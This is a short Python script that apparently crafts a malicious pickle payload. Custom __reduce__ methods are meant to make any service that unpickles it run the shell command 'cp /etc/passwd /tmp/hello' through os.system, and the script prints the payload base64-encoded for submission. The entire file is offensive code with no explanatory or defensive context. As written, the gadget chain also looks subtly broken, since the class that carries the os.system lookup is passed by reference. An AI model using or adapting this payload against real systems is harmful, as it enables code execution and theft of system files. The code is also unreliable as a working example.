import base64
import pickle
import pydoc

class Malicious:
    def __reduce__(self):
        return (pydoc.locate, ("os.system",))
        
class Test:
    def __reduce__(self):
        return (Malicious, ('cp /etc/passwd /tmp/hello',))    
        
payload = pickle.dumps(Test())
encoded_data = base64.b64encode(payload).decode()
print(encoded_data)
